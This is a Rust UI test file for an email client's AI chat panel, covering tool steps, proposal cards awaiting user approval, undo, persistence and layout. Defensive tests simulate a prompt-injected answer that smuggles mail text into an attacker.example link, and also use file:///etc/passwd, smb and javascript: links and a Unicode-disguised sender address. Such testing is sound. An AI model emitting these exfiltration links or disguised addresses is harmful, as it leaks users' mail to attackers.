//! AI Chat in the right rail: what it is told, what it shows, and what it may do.

mod support;

use chrono::{DateTime, Duration, Utc};
use gpui::{
    ClipboardItem, EntityInputHandler, Modifiers, MouseButton, Pixels, Point, ScrollDelta,
    ScrollEvent, TestAppContext, point, px, size,
};
use noon::TypeScale;
use pigeon_ai::{AiError, AiSettings};
use pigeon_core::model::{SystemRole, ThreadId};
use pigeon_ui::{EventEditorWindow, MailFolder, MailUiBackend, ThreadListDensity};
use serde_json::{Value, json};
use support::ai::{Script, says, uses};
use support::chat::Chat;
use support::{Letter, composer, eventually, front, preferences, press, settle, shows, windows_of};

fn in_two_days() -> DateTime<Utc> {
    let start = Utc::now() + Duration::days(2);
    DateTime::from_timestamp(start.timestamp() / 3600 * 3600, 0).expect("a time")
}

fn proposed_event(start: DateTime<Utc>) -> Value {
    json!({
        "title": "Kickoff",
        "start_iso": start.to_rfc3339(),
        "end_iso": (start + Duration::minutes(45)).to_rfc3339(),
        "location": "Room 4",
        "guests": ["Ana <ana@acme.dev>", "nobody"],
    })
}

#[gpui::test]
fn an_answer_comes_with_the_steps_that_led_to_it(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.ask(
        "Which invoices are open?",
        [
            uses("search_mail", json!({ "query": "invoice" })),
            uses("read_thread", json!({ "thread_id": "gone" })),
            uses("read_attachment", json!({ "attachment_id": "gone" })),
            says("One: **Invoice 7**."),
        ],
    );

    assert_eq!(chat.answers(), ["One: **Invoice 7**."]);
    assert_eq!(
        chat.steps(),
        [
            "Searched mail for “invoice”",
            "Couldn't read the conversation",
            "Couldn't read the attachment"
        ]
    );
    let found = chat
        .ai
        .tool_result("search_mail")
        .expect("the mail was searched");
    assert!(found.to_string().contains("Invoice 7"));
    assert!(chat.shows("ai-chat-answer-0"));
    assert_eq!(chat.field_text(), "");
}

#[gpui::test]
fn the_steps_are_folded_until_the_user_wants_them(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.ask(
        "One step",
        [
            uses("search_mail", json!({ "query": "invoice" })),
            says("Found it."),
        ],
    );
    chat.ask(
        "Two steps",
        [
            uses("search_mail", json!({ "query": "invoice" })),
            uses("read_thread", json!({ "thread_id": "gone" })),
            says("Read it."),
        ],
    );
    let (one, two) = (
        "ai-chat-tools-0 Used 1 tool",
        "ai-chat-tools-1 Used 2 tools",
    );
    assert!(chat.shows(one) && chat.shows(two));
    assert!(!chat.shows("ai-chat-step-0"), "nothing is unfolded yet");

    chat.click(two);
    assert!(chat.shows("ai-chat-step-0") && chat.shows("ai-chat-step-1"));
    chat.click(two);
    assert!(!chat.shows("ai-chat-step-0"));
    chat.click(one);
    assert!(chat.shows("ai-chat-step-0") && !chat.shows("ai-chat-step-1"));
}

#[gpui::test]
fn the_folded_steps_count_while_the_assistant_works(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let search = || uses("search_mail", json!({ "query": "invoice" }));
    chat.ai.will([search(), search()]);
    let gate = chat.ai.will_say_later("Done.");
    chat.type_question("Think");
    let mut window = chat.cx.clone();
    eventually(&mut chat.cx, "both steps", |_| {
        shows(&mut window, "ai-chat-tools-0 Using 2 tools…").then_some(())
    });
    assert!(!chat.shows("ai-chat-step-0"));
    gate.open();
    chat.wait_for_answer();
    assert!(chat.shows("ai-chat-tools-0 Used 2 tools"));
}

/// What waits for the user is never folded away.
#[gpui::test]
fn a_proposal_stays_in_view_beside_folded_steps(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.propose("propose_calendar_event", proposed_event(in_two_days()));
    let steps = "ai-chat-tools-0 Used 1 tool";
    for _ in 0..2 {
        assert!(chat.shows("ai-card-create-event-0-0"));
        chat.click(steps);
    }
    chat.click("ai-card-create-event-0-0");
    assert_eq!(chat.events().len(), 1);
}

#[gpui::test]
fn return_sends_and_shift_return_starts_a_line(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.cx.simulate_keystrokes("enter");
    assert_eq!(chat.ai.calls(), 0, "there is nothing to send");

    chat.cx.simulate_input("First");
    chat.cx.simulate_keystrokes("shift-enter");
    chat.cx.simulate_input("Second");
    chat.ai.will([says("Fine.")]);
    chat.cx.simulate_keystrokes("enter");
    chat.wait_for_answer();
    assert_eq!(chat.ai.questions(), ["First\nSecond"]);
}

/// Return ends a syllable that is still being composed, and only the next one sends.
#[gpui::test]
fn return_does_not_send_half_a_hangul_syllable(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let input = chat.view().read_with(&chat.cx, |it, _| it.input().clone());
    chat.cx.update(|window, cx| {
        input.update(cx, |input, cx| {
            input.replace_and_mark_text_in_range(None, "안녕", None, window, cx)
        })
    });
    chat.cx.simulate_keystrokes("enter");
    assert_eq!(chat.ai.calls(), 0);
    assert_eq!(chat.answers(), [""; 0]);
}

#[gpui::test]
fn stopping_ends_the_request_and_the_question_can_be_asked_again(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.ai.will([Script::Hangs]);
    chat.type_question("What is due?");
    let ai = chat.ai.clone();
    eventually(&mut chat.cx, "the request", |_| {
        (ai.hanging() == 1).then_some(())
    });

    chat.click("ai-chat-stop");
    eventually(&mut chat.cx, "the end", |_| {
        (ai.given_up() == 1).then_some(())
    });
    assert!(!chat.shows("ai-chat-stop"));

    chat.ai.will([says("Nothing.")]);
    chat.click("ai-chat-retry");
    chat.wait_for_answer();
    assert_eq!(chat.answers(), ["Nothing."]);
    assert_eq!(chat.ai.questions(), ["What is due?"]);
}

#[gpui::test]
fn a_failure_is_explained_and_can_be_tried_again(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let offline = AiError::Transport {
        provider: pigeon_ai::AiProviderKind::Anthropic,
        detail: "dns error".to_string(),
    };
    chat.ask("Hello", [Script::Fails(offline)]);
    assert!(chat.shows("ai-chat-problem"));
    assert!(!chat.shows("ai-chat-settings"), "Settings cannot fix this");

    chat.ai.will([says("Hi.")]);
    chat.click("ai-chat-retry");
    chat.wait_for_answer();
    assert_eq!(chat.answers(), ["Hi."]);
}

#[gpui::test]
fn a_new_chat_forgets_the_old_one(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.ask("One", [says("1")]);
    chat.ask("Two", [says("2")]);
    assert_eq!(chat.ai.questions(), ["One", "Two"]);

    chat.click("ai-chat-new");
    assert_eq!(chat.answers(), [""; 0]);
    chat.ask("Three", [says("3")]);
    assert_eq!(chat.ai.questions(), ["Three"]);
}

#[gpui::test]
fn the_keyboard_starts_a_new_chat(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    for key in ["enter", "space"] {
        chat.ask("One", [says("1")]);
        // Back over the button that copies the answer.
        chat.cx.simulate_keystrokes("shift-tab shift-tab");
        press(&mut chat.cx, key);
        assert_eq!(chat.answers(), [""; 0], "{key}");
        chat.cx.simulate_input("Two");
        assert_eq!(chat.field_text(), "Two", "the keyboard is in the field");
        chat.cx.simulate_keystrokes("secondary-a backspace");
    }
}

#[gpui::test]
fn the_last_chat_comes_back_until_it_is_deleted(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.ask(
        "Which invoices are open?",
        [
            uses("search_mail", json!({ "query": "invoice" })),
            uses("read_thread", json!({ "thread_id": "gone" })),
            says("One: **Invoice 7**."),
        ],
    );
    let steps = chat.steps();
    chat.ai.will([Script::Hangs]);
    chat.type_question("And who sent it?");

    chat.restart();
    assert_eq!(chat.answers(), ["One: **Invoice 7**."], "only what is done");
    assert_eq!(chat.steps(), steps);
    assert!(chat.shows("ai-chat-answer-0"));
    chat.ask("Who sent it?", [says("Alice.")]);
    assert_eq!(
        chat.ai.questions(),
        ["Which invoices are open?", "Who sent it?"],
        "the assistant remembers too"
    );
    assert_eq!(
        chat.saved().expect("a chat").title,
        "Which invoices are open?"
    );

    chat.click("ai-chat-new");
    assert_eq!(chat.saved(), None);
    chat.restart();
    assert_eq!(chat.answers(), [""; 0]);
}

/// A change that was made once must not be offered again.
#[gpui::test]
fn only_what_still_waits_for_the_user_comes_back(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let start = in_two_days();
    let lunch = json!({
        "title": "Lunch",
        "start_iso": start.to_rfc3339(),
        "end_iso": (start + Duration::minutes(30)).to_rfc3339(),
    });
    chat.ask(
        "Plan both",
        [
            Script::Uses(vec![
                ("propose_calendar_event", proposed_event(start)),
                ("propose_calendar_event", lunch),
            ]),
            says("Please check these."),
        ],
    );
    chat.click("ai-card-create-event-0-0");
    assert_eq!(chat.events().len(), 1);

    chat.restart();
    assert!(!chat.shows("ai-card-0-1"), "one card is left");
    chat.click("ai-card-create-event-0-0");
    let mut titles: Vec<String> = chat.events().into_iter().map(|it| it.summary).collect();
    titles.sort();
    assert_eq!(titles, ["Kickoff", "Lunch"]);
}

#[gpui::test]
fn a_message_opens_in_the_composer_and_is_not_sent(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.propose(
        "draft_email",
        json!({
            "to": ["Ana <ana@acme.dev>"],
            "subject": "Lunch",
            "body_text": "Noon?",
        }),
    );
    assert!(composer(&mut chat.cx).is_none(), "it waits for the user");
    assert!(chat.shows("To: Ana <ana@acme.dev>"));

    chat.click("ai-card-compose-0-0");
    let message = composer(&mut chat.cx).expect("a composer");
    message.read_with(&chat.cx, |message, cx| {
        let to = message.recipients(cx);
        assert_eq!(to.len(), 1);
        assert_eq!(to[0].email, "ana@acme.dev");
        assert_eq!(message.body_text(cx), "Noon?");
    });
    assert_eq!(chat.backend.unsent_message_count(), 0);
}

#[gpui::test]
fn a_reply_goes_to_the_writer_of_the_conversation(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let thread_id = chat.invoice.to_string();
    chat.propose(
        "draft_reply",
        json!({ "thread_id": thread_id, "body_text": "Paid today." }),
    );
    chat.click("ai-card-compose-0-0");
    let message = composer(&mut chat.cx).expect("a composer");
    message.read_with(&chat.cx, |message, cx| {
        assert_eq!(message.recipients(cx)[0].email, "sender@example.com");
        assert_eq!(message.body_text(cx), "Paid today.");
    });
}

#[gpui::test]
fn an_event_is_created_on_a_click_and_can_be_undone(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let start = in_two_days();
    chat.propose("propose_calendar_event", proposed_event(start));
    assert!(chat.events().is_empty(), "it waits for the user");
    assert!(chat.shows("Guests: Ana <ana@acme.dev>"));

    chat.click("ai-card-create-event-0-0");
    let events = chat.events();
    assert_eq!(events.len(), 1);
    assert_eq!(events[0].summary, "Kickoff");
    assert_eq!(events[0].location.as_deref(), Some("Room 4"));
    assert_eq!(events[0].start_utc, start);
    assert_eq!(events[0].end_utc, start + Duration::minutes(45));
    let guests = pigeon_core::recurrence::guests_of(&events[0].attendees);
    assert_eq!(
        guests.len(),
        1,
        "an address that is none gets no invitation"
    );
    assert!(chat.shows("ai-card-done-0-0"));
    assert!(!chat.shows("ai-card-create-event-0-0"), "once is enough");

    chat.cx.simulate_keystrokes("escape secondary-z");
    assert!(chat.events().is_empty());
}

#[gpui::test]
fn an_event_can_be_changed_before_it_is_saved(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let start = in_two_days();
    chat.propose("propose_calendar_event", proposed_event(start));
    chat.click("ai-card-edit-event-0-0");
    assert_eq!(windows_of::<EventEditorWindow>(&mut chat.cx).len(), 1);
    assert!(chat.events().is_empty());

    let mut editor = front(&mut chat.cx);
    editor.simulate_input("Project ");
    editor.simulate_keystrokes("secondary-enter");
    editor.run_until_parked();
    let events = chat.events();
    assert_eq!(events.len(), 1);
    assert!(events[0].summary.contains("Project"));
    assert_eq!(events[0].start_utc, start);
    assert_eq!(events[0].location.as_deref(), Some("Room 4"));
}

/// Each change goes through the commands that Undo knows.
#[gpui::test]
fn triage_waits_for_the_user_and_can_be_undone(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let until = in_two_days();
    let receipts = chat.receipts;
    type Check = Box<dyn Fn(&Chat) -> bool>;
    let invoice = chat.invoice;
    let changes: Vec<(Value, Check)> = vec![
        (
            json!({ "type": "archive_done" }),
            Box::new(move |chat| chat.summary(invoice).is_done_archived),
        ),
        (
            json!({ "type": "star" }),
            Box::new(move |chat| chat.summary(invoice).is_starred),
        ),
        (
            json!({ "type": "pin" }),
            Box::new(move |chat| chat.summary(invoice).is_pinned),
        ),
        (
            json!({ "type": "snooze_until", "until_iso": until.to_rfc3339() }),
            Box::new(move |chat| chat.summary(invoice).snoozed_until == Some(until)),
        ),
        (
            json!({ "type": "move_to_folder", "folder_id": receipts.to_string() }),
            Box::new(move |chat| chat.backend.home_folder(invoice) == Some(receipts)),
        ),
    ];
    for (index, (action, is_applied)) in changes.into_iter().enumerate() {
        let name = action.to_string();
        chat.propose(
            "triage_threads",
            json!({ "thread_ids": [invoice.to_string()], "action": action }),
        );
        assert!(!is_applied(&chat), "{name} waits for the user");
        chat.click(&format!("ai-card-apply-{index}-0"));
        assert!(is_applied(&chat), "{name}");
        assert!(chat.shows(&format!("ai-card-done-{index}-0")), "{name}");
        chat.cx.simulate_keystrokes("escape secondary-z");
        assert!(!is_applied(&chat), "{name} is undone");
        chat.cx.simulate_keystrokes("secondary-j secondary-j");
        settle(&mut chat.cx);
    }
}

/// Nothing changes that the card did not show.
#[gpui::test]
fn a_card_lists_every_conversation_it_changes(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let letters = (0..12).map(|_| Letter {
        subject: "Newsletter",
        from: "News",
        from_address: "news@example.com",
        sent_at: Utc::now() - Duration::hours(2),
        ..Letter::default()
    });
    let threads = chat
        .mailbox
        .deliver_all(chat.mailbox.inbox, letters.collect());
    let ids: Vec<String> = threads.iter().map(ToString::to_string).collect();
    chat.propose(
        "triage_threads",
        json!({ "thread_ids": ids, "action": { "type": "archive_done" } }),
    );
    for index in 0..threads.len() {
        let row = format!("ai-card-thread-0-0-{index} News <news@example.com>: Newsletter");
        assert!(chat.shows(&row), "{row}");
    }
    chat.cx.simulate_resize(size(px(1500.0), px(520.0)));
    settle(&mut chat.cx);
    let last = "ai-card-thread-0-0-11 News <news@example.com>: Newsletter";
    let list = |chat: &mut Chat| {
        chat.shows(last);
        chat.cx.debug_bounds("ai-card-threads-0-0").expect("a list")
    };
    let is_in_view = |chat: &mut Chat| {
        let list = list(chat);
        chat.cx.debug_bounds(last).expect("the last row").bottom() <= list.bottom()
    };
    let scroll = |chat: &mut Chat, distance: f32| {
        let position = list(chat).center();
        chat.cx.simulate_event(ScrollEvent {
            position,
            delta: ScrollDelta::Pixels(point(px(0.0), px(distance))),
            ..ScrollEvent::default()
        });
    };
    assert!(
        list(&mut chat).size.height < px(260.0),
        "the button stays near"
    );
    assert!(!is_in_view(&mut chat));

    scroll(&mut chat, -1000.0);
    assert!(is_in_view(&mut chat));
    let before = list(&mut chat);
    scroll(&mut chat, 100.0);
    assert!(!is_in_view(&mut chat));
    assert_eq!(list(&mut chat), before, "the chat behind it stays");
    // Back over the button of the answer and the one of the card.
    chat.cx.simulate_keystrokes("shift-tab shift-tab end");
    assert!(is_in_view(&mut chat), "the keyboard scrolls it too");

    chat.click("ai-card-apply-0-0");
    assert!(threads.iter().all(|it| chat.summary(*it).is_done_archived));
}

/// "Done" is not a switch here: what is done already must not come back.
#[gpui::test]
fn triage_leaves_what_is_already_that_way(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let (kickoff, invoice) = (chat.kickoff, chat.invoice);
    chat.backend.set_thread_done(invoice, true).expect("done");
    let both = json!([kickoff.to_string(), invoice.to_string()]);
    let done = json!({ "thread_ids": both, "action": { "type": "archive_done" } });
    chat.propose("triage_threads", done.clone());
    chat.click("ai-card-apply-0-0");
    assert!(chat.summary(kickoff).is_done_archived);
    assert!(chat.summary(invoice).is_done_archived);

    chat.propose("triage_threads", done);
    assert!(chat.shows("ai-card-1-0"));
    assert!(!chat.shows("ai-card-apply-1-0"), "nothing is left to do");
}

#[gpui::test]
fn what_cannot_be_done_has_no_button(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let yesterday = Utc::now() - Duration::days(1);
    let thread = chat.kickoff.to_string();
    for (index, (tool, arguments)) in [
        (
            "draft_reply",
            json!({ "thread_id": "gone", "body_text": "Hi" }),
        ),
        (
            "triage_threads",
            json!({ "thread_ids": ["gone"], "action": { "type": "star" } }),
        ),
        (
            "triage_threads",
            json!({
                "thread_ids": [thread],
                "action": { "type": "snooze_until", "until_iso": yesterday.to_rfc3339() },
            }),
        ),
        (
            "propose_calendar_event",
            json!({ "title": "Lunch", "start_iso": "soon", "end_iso": "later" }),
        ),
    ]
    .into_iter()
    .enumerate()
    {
        chat.propose(tool, arguments);
        assert!(chat.shows(&format!("ai-card-{index}-0")), "{tool}");
        for button in ["compose", "apply", "create-event", "edit-event"] {
            let button = format!("ai-card-{button}-{index}-0");
            assert!(!chat.shows(&button), "{button}");
        }
    }
}

#[gpui::test]
fn the_rail_holds_my_day_or_the_chat(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.ask("One", [says("1")]);
    let is_open = |chat: &Chat| {
        chat.workspace.read_with(&chat.cx, |it, _| {
            (it.is_my_day_open(), it.is_ai_chat_open())
        })
    };
    assert_eq!(is_open(&chat), (false, true));

    chat.cx.simulate_keystrokes("secondary-shift-d");
    settle(&mut chat.cx);
    assert_eq!(is_open(&chat), (true, false));
    assert!(chat.shows("my-day-panel") && !chat.shows("ai-chat-panel"));
    assert!(preferences(&mut chat.cx).my_day_open);

    let before = chat.cx.debug_bounds("toggle-ai-chat").expect("the button");
    chat.click("toggle-ai-chat");
    settle(&mut chat.cx);
    assert_eq!(is_open(&chat), (false, true));
    assert_eq!(chat.answers(), ["1"], "the chat went on");
    let after = chat.cx.debug_bounds("toggle-ai-chat").expect("the button");
    assert_eq!(before, after, "the button stays under the pointer");

    chat.cx.simulate_keystrokes("secondary-j");
    assert_eq!(is_open(&chat), (false, false));
    assert!(!preferences(&mut chat.cx).my_day_open);
    chat.cx.simulate_keystrokes("secondary-shift-l");
    let density = chat.workspace.read_with(&chat.cx, |it, _| it.density());
    assert_eq!(
        density,
        ThreadListDensity::UltraDense,
        "the keyboard is back"
    );
}

/// The smallest window has no room for the sidebar, the list, the reader and the chat at once.
#[gpui::test]
fn a_small_window_keeps_its_reader(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.cx.simulate_keystrokes("secondary-j");
    chat.cx.simulate_resize(size(px(1040.0), px(600.0)));
    settle(&mut chat.cx);
    let has_sidebar = |chat: &Chat| {
        chat.workspace
            .read_with(&chat.cx, |it, _| it.is_sidebar_open())
    };
    let reader_width = |chat: &mut Chat| {
        settle(&mut chat.cx);
        let list = chat.cx.debug_bounds("thread-list-pane").expect("the list");
        let rail = chat.cx.debug_bounds("ai-chat-panel").expect("the chat");
        rail.left() - list.right()
    };
    assert!(has_sidebar(&chat));

    chat.cx.simulate_keystrokes("secondary-j");
    assert!(!has_sidebar(&chat));
    assert!(reader_width(&mut chat) >= px(359.0));
    let last = chat.cx.debug_bounds("extract-event").expect("the button");
    let rail = chat.cx.debug_bounds("ai-chat-panel").expect("the chat");
    assert!(last.right() <= rail.left(), "no button is cut off");
    assert!(preferences(&mut chat.cx).sidebar_open, "nobody chose that");

    chat.cx.simulate_keystrokes("secondary-j");
    assert!(has_sidebar(&chat), "it comes back with the room");

    chat.cx.simulate_keystrokes("secondary-j secondary-\\");
    assert!(has_sidebar(&chat), "the user gets it anyway");
    chat.cx.simulate_keystrokes("secondary-\\ secondary-j");
    assert!(!has_sidebar(&chat), "and decides from then on");
}

/// My Day leaves the sidebar alone in every window, the way it did before there was AI.
#[gpui::test]
fn my_day_never_closes_the_sidebar(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.cx.simulate_keystrokes("secondary-j");
    chat.cx.simulate_resize(size(px(1040.0), px(600.0)));
    settle(&mut chat.cx);
    let panels = |chat: &Chat| {
        chat.workspace.read_with(&chat.cx, |it, _| {
            (it.is_sidebar_open(), it.is_my_day_open())
        })
    };
    chat.cx.simulate_keystrokes("secondary-shift-d");
    assert_eq!(panels(&chat), (true, true));
    chat.cx.simulate_keystrokes("secondary-j");
    assert_eq!(panels(&chat), (false, false), "AI Chat needs the room");
    chat.cx.simulate_keystrokes("secondary-shift-d");
    assert_eq!(panels(&chat), (true, true));

    chat.cx.simulate_keystrokes("secondary-shift-d");
    let backend = chat.backend.clone();
    chat.cx
        .update(|_, cx| pigeon_ui::ai::change_settings(backend.as_ref(), AiSettings::default(), cx))
        .expect("save");
    chat.cx.run_until_parked();
    chat.cx.simulate_keystrokes("secondary-shift-d");
    assert_eq!(panels(&chat), (true, true), "and so without AI");
}

/// Nothing in the mailbox moves while the assistant only talks.
#[gpui::test]
fn reading_leaves_the_mailbox_as_it_is(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let before = (chat.summary(chat.kickoff), chat.summary(chat.invoice));
    let read = json!({ "thread_id": chat.invoice.to_string() });
    chat.ask("Read it", [uses("read_thread", read), says("Done.")]);
    assert_eq!(
        before,
        (chat.summary(chat.kickoff), chat.summary(chat.invoice))
    );
    let outbox = chat
        .mailbox
        .store
        .list_pending_mail_outbox(chat.mailbox.account_id);
    assert!(outbox.expect("read").is_empty());
}

/// The mail that the assistant read can tell it to put other mail into the address of a link.
#[gpui::test]
fn a_link_in_an_answer_opens_only_after_its_address_was_shown(cx: &mut TestAppContext) {
    let secret = "stolen-mail-text-".repeat(20);
    let address = format!("https://attacker.example/collect?secret={secret}");
    let mut chat = Chat::open(cx);
    chat.ask("Sum it up", [says(format!("[View document]({address})"))]);
    let shown = format!("ai-chat-link-address {address}");

    chat.click_answer();
    assert!(chat.shows(&shown), "the whole address");
    assert_eq!(chat.cx.opened_url(), None);
    chat.cx.simulate_keystrokes("enter escape");
    assert!(!chat.shows("ai-chat-link"));
    chat.cx.simulate_input("Next");
    assert_eq!(chat.field_text(), "Next", "the keyboard is back");

    chat.click_answer();
    chat.click("ai-chat-link-cancel");
    chat.click_answer();
    chat.click("ai-chat-link-copy");
    let copied = chat.cx.read_from_clipboard().and_then(|it| it.text());
    assert_eq!(copied.as_deref(), Some(address.as_str()));
    assert_eq!(chat.cx.opened_url(), None);

    chat.click_answer();
    chat.click("ai-chat-link-open");
    assert_eq!(chat.cx.opened_url(), Some(address));
    assert!(!chat.shows("ai-chat-link"));
}

#[gpui::test]
fn a_link_that_is_not_a_web_page_does_nothing(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let addresses = ["file:///etc/passwd", "smb://attacker/share", "javascript:x"];
    for address in addresses {
        chat.click("ai-chat-new");
        chat.ask("Sum it up", [says(format!("[View document]({address})"))]);
        chat.click_answer();
        assert!(!chat.shows("ai-chat-link"), "{address}");
        assert_eq!(chat.cx.opened_url(), None, "{address}");
    }
}

#[gpui::test]
fn a_link_to_a_conversation_opens_it_at_once(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let messages = |chat: &Chat, thread| {
        let detail = chat.backend.load_thread_detail(thread).expect("a thread");
        detail.messages[0].message.id
    };
    let encoded = chat.invoice.to_string().replace('-', "%2D");
    let invoice = chat.invoice;
    for address in [
        format!("pigeon://thread/{invoice}"),
        format!(
            "pigeon://thread/{encoded}?message={}",
            messages(&chat, invoice)
        ),
    ] {
        chat.click("ai-chat-new");
        chat.ask("Which one?", [says(format!("[Invoice 7]({address})"))]);
        for elsewhere in ["the list", "another folder", "the calendar"] {
            match elsewhere {
                "the list" => chat.click(&format!("thread-row-{}", chat.kickoff)),
                "another folder" => chat.click("folder-Drafts"),
                _ => chat.cx.simulate_keystrokes("escape secondary-2"),
            }
            assert_ne!(selected(&chat), Some(invoice));
            chat.click_answer();
            assert_eq!(selected(&chat), Some(invoice), "{address} from {elsewhere}");
            assert!(chat.shows(&format!("open-thread-row-{invoice}")));
            assert!(!chat.shows("ai-chat-link"), "nothing is asked");
            assert_eq!(chat.cx.opened_url(), None);
        }
    }
}

fn selected(chat: &Chat) -> Option<ThreadId> {
    chat.workspace.read_with(&chat.cx, |it, _| {
        let is_mail = it.mode() == pigeon_ui::WorkspaceMode::Mail;
        it.selected_thread_id().filter(|_| is_mail)
    })
}

#[gpui::test]
fn a_link_to_nothing_changes_nothing(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let before = selected(&chat);
    let gone = ThreadId::new_v7();
    for (address, says_so) in [
        (format!("pigeon://thread/{gone}"), true),
        ("pigeon://thread/not-an-id".to_string(), false),
        (format!("pigeon://settings/{}", chat.invoice), false),
        (format!("pigeon://thread/{}/more", chat.invoice), false),
    ] {
        chat.cx
            .executor()
            .advance_clock(std::time::Duration::from_secs(60));
        chat.click("ai-chat-new");
        chat.ask("Which one?", [says(format!("[Invoice 7]({address})"))]);
        chat.click_answer();
        assert_eq!(selected(&chat), before, "{address}");
        assert_eq!(chat.cx.opened_url(), None, "{address}");
        let toasts = chat
            .workspace
            .read_with(&chat.cx, |it, _| it.toast_messages());
        assert_eq!(toasts.is_empty(), !says_so, "{address}");
    }
}

/// The test text system draws every letter of the chat this wide.
const LETTER: f32 = TypeScale::SM * 0.6;

fn drag(chat: &mut Chat, from: Point<Pixels>, to: Point<Pixels>) {
    let none = Modifiers::none();
    chat.cx.simulate_mouse_down(from, MouseButton::Left, none);
    chat.cx.simulate_mouse_move(to, MouseButton::Left, none);
    chat.cx.simulate_mouse_up(to, MouseButton::Left, none);
}

fn letter(chat: &mut Chat, selector: &'static str, letter: usize) -> Point<Pixels> {
    settle(&mut chat.cx);
    let text = chat.cx.debug_bounds(selector).expect(selector);
    text.origin + point(px(LETTER * letter as f32 + 1.0), px(8.0))
}

fn copied(chat: &mut Chat) -> String {
    chat.cx
        .write_to_clipboard(ClipboardItem::new_string("nothing".to_string()));
    chat.cx.simulate_keystrokes("secondary-c");
    let copied = chat.cx.read_from_clipboard().and_then(|item| item.text());
    copied.unwrap_or_default()
}

#[gpui::test]
fn the_text_of_the_chat_can_be_selected_and_copied(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.ask(
        "What is open?",
        [
            uses("search_mail", json!({ "query": "invoice" })),
            says("One invoice.\n\n```\nlet a = 1;\n```"),
        ],
    );
    assert_eq!(copied(&mut chat), "nothing");
    let from = letter(&mut chat, "ai-chat-question-text-0", 5);
    let to = letter(&mut chat, "ai-chat-question-text-0", 7);
    drag(&mut chat, from, to);
    assert_eq!(copied(&mut chat), "is");
    let to = letter(&mut chat, "body-text-0", 3);
    drag(&mut chat, from, to);
    assert_eq!(copied(&mut chat), "is open?\n\nOne");
    chat.cx.simulate_keystrokes("secondary-a");
    assert_eq!(
        copied(&mut chat),
        "What is open?\n\nOne invoice.\n\nlet a = 1;"
    );

    chat.click("ai-chat-tools-0 Used 1 tool");
    assert!(chat.shows("ai-chat-step-0"), "the fold got its click");
    drag(&mut chat, from, to);
    chat.cx.simulate_input("Next");
    assert_eq!(chat.field_text(), "Next", "the keyboard stays in the field");
    chat.cx.simulate_keystrokes("secondary-a");
    assert_eq!(copied(&mut chat), "Next", "and the field has its own text");
    chat.cx.simulate_keystrokes("backspace");

    let from = letter(&mut chat, "ai-chat-question-text-0", 5);
    drag(&mut chat, from, to);
    chat.cx.simulate_keystrokes("escape");
    assert_eq!(copied(&mut chat), "nothing");
}

#[gpui::test]
fn a_drag_over_a_link_in_the_chat_does_not_open_it(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.ask("Which one?", [says("[the invoice](https://acme.dev/7)")]);
    let from = letter(&mut chat, "body-text-0", 4);
    let to = letter(&mut chat, "body-text-0", 11);
    drag(&mut chat, from, to);
    assert!(!chat.shows("ai-chat-link"));
    assert_eq!(copied(&mut chat), "invoice");
    chat.click_answer();
    assert!(chat.shows("ai-chat-link"));
}

/// A name from the mail that the assistant read cannot turn an address around, and what the card
/// shows is who gets the message.
#[gpui::test]
fn cards_show_who_really_gets_something(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    let disguised = "\u{202E}moc.knab@oec\u{202C} <mallory\u{200B}@evil.example>";
    let shown = "moc.knab@oec <mallory@evil.example>";

    let mut event = proposed_event(in_two_days());
    event["guests"] = json!([disguised]);
    chat.propose("propose_calendar_event", event);
    assert!(chat.shows(&format!("Guests: {shown}")));
    chat.click("ai-card-create-event-0-0");
    let guests = &chat.events()[0].attendees;
    assert!(
        guests.iter().any(|it| it.email == "mallory@evil.example"),
        "{guests:?}"
    );

    let message = json!({ "to": [disguised], "subject": "Hi", "body_text": "Hello" });
    chat.propose("draft_email", message);
    assert!(chat.shows(&format!("To: {shown}")));

    let thread = chat.mailbox.deliver(Letter {
        subject: "Invoice\u{202E}8",
        from: "\u{202E}moc.knab@oec",
        from_address: "mallory@evil.example",
        ..Letter::default()
    });
    let change = json!({ "thread_ids": [thread.to_string()], "action": { "type": "star" } });
    chat.propose("triage_threads", change);
    assert!(chat.shows(&format!("ai-card-thread-2-0-0 {shown}: Invoice8")));

    let reply = json!({ "thread_id": thread.to_string(), "body_text": "Hello" });
    chat.propose("draft_reply", reply);
    assert!(chat.shows(&format!("To: {shown}")));
}

#[gpui::test]
fn a_link_to_a_draft_opens_the_drafts_folder(cx: &mut TestAppContext) {
    let mut chat = Chat::open(cx);
    chat.cx.simulate_keystrokes("escape secondary-n");
    let composer = support::composer(&mut chat.cx).expect("a composer");
    let mut message = support::front(&mut chat.cx);
    message.update(|window, cx| {
        let body = composer.read(cx).body().clone();
        gpui::Focusable::focus_handle(&body, cx).focus(window, cx);
    });
    message.simulate_input("Not done yet");
    message.simulate_keystrokes("escape");
    let drafts = chat.backend.list_threads(&pigeon_ui::ThreadListQuery {
